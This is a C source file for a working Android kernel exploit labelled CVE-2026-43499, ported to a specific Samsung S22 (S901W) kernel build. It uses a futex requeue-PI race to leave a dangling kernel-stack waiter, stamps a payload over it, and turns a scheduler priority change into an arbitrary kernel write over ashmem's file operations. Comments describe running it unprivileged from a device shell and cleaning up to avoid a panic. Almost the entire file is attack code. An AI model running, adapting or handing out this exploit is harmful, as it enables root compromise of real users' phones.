/*
 * CVE-2026-43499 — S901W / S22, 5.10.168-android12-9-27760517-abS901WVLS4DWL3.
 *
 * Ported from b0q (S22 Ultra, 5.10.226).  The original exp64 binary (armeabi-v7a
 * static PIE, execve'd by the 64-bit preload) is retired: __arm64_compat_sys_setsockopt
 * is a ENOSYS stub on this kernel, so the 32-bit compat stamp path is dead.
 * The waiter, stamper, owner, and consumer all run as 64-bit threads in a single
 * process.  do_stamp_stack() calls native setsockopt (optlen=264) directly.
 *
 * The 64-bit futex path (__arm64_sys_futex → do_futex → futex_wait_requeue_pi)
 * allocates rt_mutex_waiter on the waiter's kernel stack identically to the
 * 32-bit path — the bug is in the kernel futex logic, not the ABI.
 *
 * Payload buffer is still passed via an inherited memfd (argv[1] = decimal fd)
 * for consistency with the 64-bit orchestrator side:
 *
 *   argv[1] = decimal fd of the memfd (buffer: 16 uint64_t words = 128 bytes)
 */
#define _GNU_SOURCE

#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <signal.h>
#include <time.h>
#include <unistd.h>

#include "utils.h"

#ifndef pr_debug
#define pr_debug(fmt, ...) ((void)0)
#endif

FILE *g_logfile = NULL;
/* ------------------------------------------------------------------ */
/*  Constants                                                          */
/* ------------------------------------------------------------------ */

#define WAITER_WAIT_SEC     5
/* The consumer fires with no settle delay by default
 * (exp64_CONSUMER_DELAY_US overrides) — see consumer_thread. */
#define WAITER_RT_PRIO      99
#define CONSUMER_RT_PRIO    98

/* Payload: 16 uint64_t words = 128 bytes, written by exp_stack_once(). */
#define EXP_BUFFER_BYTES 128
#define EXP_BUFFER_WORDS (EXP_BUFFER_BYTES / sizeof(uint64_t))

/* ------------------------------------------------------------------ */
/*  Shared state                                                       */
/* ------------------------------------------------------------------ */

static uint32_t f_wait;
static uint32_t f_pi_target;
static uint32_t f_pi_chain;

static atomic_int g_waiter_tid;
static atomic_int g_waiter_ready;
static atomic_int g_waiter_waiting;
static atomic_int g_owner_started;
atomic_int g_consumer_go;
atomic_int g_consumer_done;
static uint64_t g_payload_buffer[EXP_BUFFER_WORDS];

/*
 * sched_setattr ABI struct (same layout on 32-bit and 64-bit;
 * the kernel interprets it via the .size field).
 */
struct local_sched_attr {
    uint32_t size;
    uint32_t sched_policy;
    uint64_t sched_flags;
    int32_t  sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime;
    uint64_t sched_deadline;
    uint64_t sched_period;
};

static long sched_setattr_rt(int tid, int rt_prio) {
    struct local_sched_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size           = sizeof(attr);
    attr.sched_policy   = 1 /* SCHED_FIFO */;
    attr.sched_priority = rt_prio;
    return syscall(__NR_sched_setattr, tid, &attr, 0);
}

void do_stamp_stack(uint64_t *buf);

/* ------------------------------------------------------------------ */
/*  PI self-clean                                                      */
/* ------------------------------------------------------------------ */
/*
 * The exploit leaves THIS thread's task->pi_blocked_on dangling to the
 * consumed rt_mutex_waiter on its kernel stack.  Any later PI operation on
 * this task re-walks that stale waiter; if its ->task field is no longer our
 * fake_task, try_to_wake_up() locks a wild p->pi_lock and the kernel panics
 * (observed: queued_spin_lock_slowpath <- try_to_wake_up <- rt_mutex_adjust_
 * prio_chain <- rt_mutex_adjust_pi <- sched_setattr).
 *
 * We clear it with a *legitimate* kernel path instead of writing task_struct
 * (which HARDENED_USERCOPY blocks): blocking on a fresh PI futex makes
 * task_blocks_on_rt_mutex() overwrite pi_blocked_on with a real waiter, and
 * remove_waiter() then sets it to NULL when the lock is acquired
 * (Image remove_waiter @0x19d914: str xzr,[x19,#0x900]).
 *
 * The holder thread is created BEFORE the dangling pointer exists, so no
 * clone() runs while the stale waiter is live.
 */
static uint32_t f_clean;
static pthread_t g_clean_thread;
static atomic_int g_clean_start;
static atomic_int g_clean_ready;
static atomic_int g_clean_entered;
static atomic_int g_clean_done;

static void *clean_holder(void *arg __attribute__((unused))) {
    while (!atomic_load(&g_clean_start))
        usleep(500);
    /* Become f_clean's PI owner so the waiter's LOCK_PI must block. */
    syscall(__NR_futex, &f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    atomic_store(&g_clean_ready, 1);
    while (!atomic_load(&g_clean_entered))
        usleep(250);
    /* The waiter has issued LOCK_PI; give it time to reach
     * task_blocks_on_rt_mutex (which overwrites pi_blocked_on), then release
     * so it acquires and remove_waiter() nulls pi_blocked_on.  No deadlock:
     * the holder never waits on the lock after releasing. */
    usleep(20000);
    syscall(__NR_futex, &f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void pi_cleanup_self(void) {
    atomic_store(&g_clean_start, 1);
    while (!atomic_load(&g_clean_ready))
        usleep(1000);
    atomic_store(&g_clean_entered, 1);
    /* Blocks; task_blocks_on_rt_mutex overwrites the stale pi_blocked_on,
     * then remove_waiter() nulls it once the holder releases. */
    syscall(__NR_futex, &f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    syscall(__NR_futex, &f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    pthread_join(g_clean_thread, NULL);
    pr_info("pi_cleanup: dangling pi_blocked_on nulled\n");
    atomic_store(&g_clean_done, 1);
}

/* Empty handler: SIGUSR1 only exists to break the stamp thread out of
 * pselect6 so it can run pi_cleanup_self().  No SA_RESTART. */
static void sig_noop(int s) { (void)s; }

/* ------------------------------------------------------------------ */
/*  Thread: waiter                                                     */
/* ------------------------------------------------------------------ */

static void *waiter_thread(void *arg __attribute__((unused))) {
    pin_to_core(2);
    int tid = (int)syscall(__NR_gettid);
    atomic_store(&g_waiter_tid, tid);

    /* Pre-create the cleanup holder before any dangling pi_blocked_on exists. */
    pthread_create(&g_clean_thread, NULL, clean_holder, NULL);

    /*
     * FIFO preset is opt-in (exp64_RT=1, e.g. QEMU-root runs).  Default is
     * the unprivileged-device path: the waiter stays in CFS.  The FIFO
     * guards against a CFS task being tick-preempted while parked in its
     * userspace spin — __schedule/put_prev_entity frames reuse its kernel
     * stack and land on the stale waiter (observed under TCG: PAC-signed
     * put_prev_entity LR in waiter->lock).  On real hardware the parked
     * window is microseconds, and each attempt runs in a fresh child, so
     * the residual race is covered by retries.  Must happen before any
     * futex op: once pi_blocked_on exists, a priority change on this task
     * would itself trigger the chain walk.
     */
    if (getenv("exp64_RT")) {
        struct local_sched_attr rt = {
            .size           = sizeof(rt),
            .sched_policy   = 1 /* SCHED_FIFO */,
            .sched_priority = WAITER_RT_PRIO,
        };
        syscall(__NR_sched_setattr, 0, &rt, 0);
    }

    /* Step 1: lock pi_chain (become PI owner of pi_chain). */
    if (syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0,
                NULL, NULL, 0) != 0) {
        pr_warning("waiter: LOCK_PI(chain) failed errno=%d\n", errno);
        return NULL;
    }

    atomic_store(&g_waiter_ready, 1);

    /* Wait for owner to lock pi_target and block on pi_chain. */
    while (!atomic_load(&g_owner_started))
        usleep(1000);

    /* Step 2: FUTEX_WAIT_REQUEUE_PI.
     * This allocates rt_mutex_waiter on our kernel stack and sets
     * our ->pi_blocked_on to point at it.
     */
    struct timespec timeout;
    syscall(__NR_clock_gettime, CLOCK_MONOTONIC, &timeout);
    timeout.tv_sec += WAITER_WAIT_SEC;

    atomic_store(&g_waiter_waiting, 1);

    pr_info("waiter: FUTEX_WAIT_REQUEUE_PI on f_wait -> pi_target\n");
    syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0,
            &timeout, &f_pi_target, 0);
    pr_debug("waiter: returned from WRPI (errno=%d should be 110(ETIMEDOUT))\n",
             errno);

    /* Step 3: unlock pi_chain.  After this, pi_blocked_on is STILL
     * dangling (the bug: CMP_REQUEUE_PI cleaned main's, not ours).
     */
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);

    /* Step 4: stamp our own kernel stack with the payload buffer. */
    do_stamp_stack(g_payload_buffer);

    /*
     * Chain consumed (do_stamp_stack returns only after g_consumer_done).
     * Null the dangling pi_blocked_on through the legitimate PI-futex path,
     * then park with zero CPU.  After this the stack no longer holds a live
     * pi_blocked_on, so later PI operations cannot re-walk stale state.
     */
    pi_cleanup_self();

    while (1)
        sleep(600);

    return NULL;
}

/* ------------------------------------------------------------------ */
/*  Thread: owner                                                      */
/* ------------------------------------------------------------------ */

static void *owner_thread(void *arg __attribute__((unused))) {
    /* Lock pi_target first. */
    if (syscall(__NR_futex, &f_pi_target, FUTEX_LOCK_PI, 0,
                NULL, NULL, 0) != 0) {
        pr_warning("owner: LOCK_PI(target) failed errno=%d\n", errno);
        return NULL;
    }

    while (!atomic_load(&g_waiter_ready))
        usleep(1000);

    atomic_store(&g_owner_started, 1);

    /* Try to lock pi_chain -- blocks because waiter holds it.
     * This creates the lock chain needed for the deadlock.
     */
    pr_debug("owner: LOCK_PI(chain) -- will block\n");
    syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    pr_debug("owner: LOCK_PI(chain) acquired\n");

    while (1)
        sleep(600);
    return NULL;
}

/* ------------------------------------------------------------------ */
/*  Thread: consumer                                                   */
/* ------------------------------------------------------------------ */

static void *consumer_thread(void *arg __attribute__((unused))) {
    pin_to_core(3);
    int tid = 0;
    while (!(tid = atomic_load(&g_waiter_tid)))
        usleep(1000);

    while (!atomic_load(&g_consumer_go))
        ;

    /* WLZ: the stamp thread is *blocked inside do_select* (pselect6) when
     * the consumer fires, so a settle delay is both harmless and necessary:
     * the fd_set bitmaps are copied a few microseconds after g_consumer_go
     * is raised, and nothing can clobber them afterwards while the thread
     * sleeps.  15..50 ms covers scheduling jitter on the device.
     * Tunable via exp64_CONSUMER_DELAY_US for experiments. */
    {
        const char *d = getenv("exp64_CONSUMER_DELAY_US");
        long delay_us = d ? atol(d) : 20000;
        if (delay_us > 0)
            usleep(delay_us);
    }

    if (!atomic_load(&g_consumer_go)) {
        pr_warning("consumer: missed the window\n");
        return NULL;
    }

    /*
     * Trigger: an RT-priority DROP (FIFO 99 -> 98) on the waiter:
     * sched_setattr -> __sched_setscheduler -> rt_mutex_adjust_pi
     * -> rt_mutex_adjust_prio_chain step [7] rt_mutex_dequeue(lock, waiter)
     * -> rb_erase_cached(&waiter->tree_entry, &fake_lock->waiters)
     * -> rb_set_parent(child=rb_left, parent=pc&~3) writes fake_fops
     *    into ashmem_misc.fops.
     * The waiter STAYS in RT class the whole time — a CFS transition
     * (SCHED_BATCH) would let the tick preempt it inside sched_setattr's
     * own window and clobber the parked payload (put_prev_entity LR in
     * waiter->lock, observed twice).
     */
    pr_debug("consumer: calling sched_setattr on TID %d\n", tid);
    long ret;
    if (getenv("exp64_RT")) {
        /* RT-priority DROP (FIFO 99 -> 98): the QEMU-root trigger; the
         * waiter stays in RT class, so no tick can clobber the parked
         * payload inside sched_setattr's window (TCG stretches it). */
        ret = sched_setattr_rt(tid, CONSUMER_RT_PRIO);
    } else {
        /* Default trigger — works unprivileged (device shell): any
         * sched_setattr runs rt_mutex_adjust_pi() on the target
         * (S901W sched/core.c, pi=true).  A CFS nice bump needs no
         * privilege and is a REAL change (fresh child per attempt:
         * nice 0 -> 1), so the no-op early return can't skip the pi
         * walk. */
        struct local_sched_attr attr;
        memset(&attr, 0, sizeof(attr));
        attr.size           = sizeof(attr);
        attr.sched_policy   = 0 /* SCHED_OTHER */;
        attr.sched_nice     = 1;
        ret = syscall(__NR_sched_setattr, tid, &attr, 0);
        if (ret != 0 && errno == EPERM)
            ret = sched_setattr_rt(tid, CONSUMER_RT_PRIO);
    }
    pr_info("consumer: trigger ret=%ld errno=%d (%s)\n", ret, errno,
            getenv("exp64_RT") ? "rt-drop" : "cfs-nice");

    atomic_store(&g_consumer_done, 1);

    while (1)
        sleep(600);
    return NULL;
}

/* ------------------------------------------------------------------ */
/*  main                                                               */
/* ------------------------------------------------------------------ */

int main(int argc, char **argv) {
    if (argc < 2) {
        pr_warning("usage: %s <buffer_fd>\n", argv[0]);
        return 1;
    }

    /* Read the payload from the inherited memfd (see exp_stack_once). */
    int buf_fd = atoi(argv[1]);
    ssize_t n = pread(buf_fd, g_payload_buffer, EXP_BUFFER_BYTES, 0);
    if (n != EXP_BUFFER_BYTES) {
        pr_warning("buffer fd %d unreadable: pread=%zd errno=%d\n",
                   buf_fd, n, errno);
        return 1;
    }

    setvbuf(stdout, NULL, _IONBF, 0);
    pr_info("CVE-2026-43499 WLZ-AN00 pid=%d\n", getpid());

    pthread_t waiter, owner, consumer;

    /* SIGUSR1 (no SA_RESTART) wakes the stamp thread out of pselect6 for
     * pi_cleanup_self(); install before any thread parks. */
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = sig_noop;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGUSR1, &sa, NULL);

    pthread_create(&waiter,   NULL, waiter_thread,   NULL);
    pthread_create(&owner,    NULL, owner_thread,    NULL);
    pthread_create(&consumer, NULL, consumer_thread, NULL);

    /* Wait until waiter is inside FUTEX_WAIT_REQUEUE_PI and owner
     * has started (blocked on pi_chain).
     */
    while (!atomic_load(&g_waiter_waiting) ||
           !atomic_load(&g_owner_started))
        usleep(1000);

    /* Give the scheduler a moment to settle. */
    usleep(200000);

    /*
     * Trigger the deadlock -- CMP_REQUEUE_PI with val=1.
     *
     * This causes rt_mutex_start_proxy_lock to clean the WRONG thread's
     * pi_blocked_on, leaving the waiter's dangling to its kernel stack.
     */
    pr_info("main: FUTEX_CMP_REQUEUE_PI on f_wait -> pi_target\n");
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1,
            (void *)1, &f_pi_target, 0);
    pr_debug("main: CMP_REQUEUE_PI returned (errno=%d should be 35(EDEADLK))\n",
             errno);

    /* Wait for the exploit chain to finish (or crash). */
    while (!atomic_load(&g_consumer_done))
        usleep(5000);

    /* Break the stamp thread out of pselect6 and wait (bounded) for it to
     * null the dangling pi_blocked_on via pi_cleanup_self(). */
    {
        int wtid = atomic_load(&g_waiter_tid);
        if (wtid > 0)
            syscall(__NR_tgkill, (pid_t)getpid(), wtid, SIGUSR1);
        for (int i = 0; i < 3000 && !atomic_load(&g_clean_done); i++)
            usleep(1000);
    }

    /* The arb-write happens inside the consumer's sched_setattr() walk. */
    usleep(20000);
    pr_info("main: exploit chain complete (pi_clean_done=%d).\n",
            atomic_load(&g_clean_done));

    /* Report completion to the parent through argv[2] (a pipe write end) and
     * then park.
     *
     * pi_blocked_on has now been nulled by pi_cleanup_self(), so this process
     * is no longer a "keeper" for a dangling waiter: it is safe to be reaped.
     * We keep it parked anyway (cheap, avoids a zombie the parent never
     * reaps) so a future cleanup change can never reintroduce the old
     * "tear down a live pi_blocked_on" class of panic. */
    int done_fd = argc > 2 ? atoi(argv[2]) : -1;
    if (done_fd >= 0) {
        ssize_t wr = write(done_fd, "D", 1);
        pr_info("main: reported done fd=%d ret=%zd errno=%d\n", done_fd, wr,
                errno);
        close(done_fd);
    }

    /* Detach stdio so adbd/parent shell sees EOF and exits immediately. */
    int nd = open("/dev/null", O_RDWR);
    if (nd >= 0) {
        dup2(nd, 0);
        dup2(nd, 1);
        dup2(nd, 2);
        if (nd > 2) close(nd);
    }

    for (;;) {
        pause();
    }
    return 0;
}
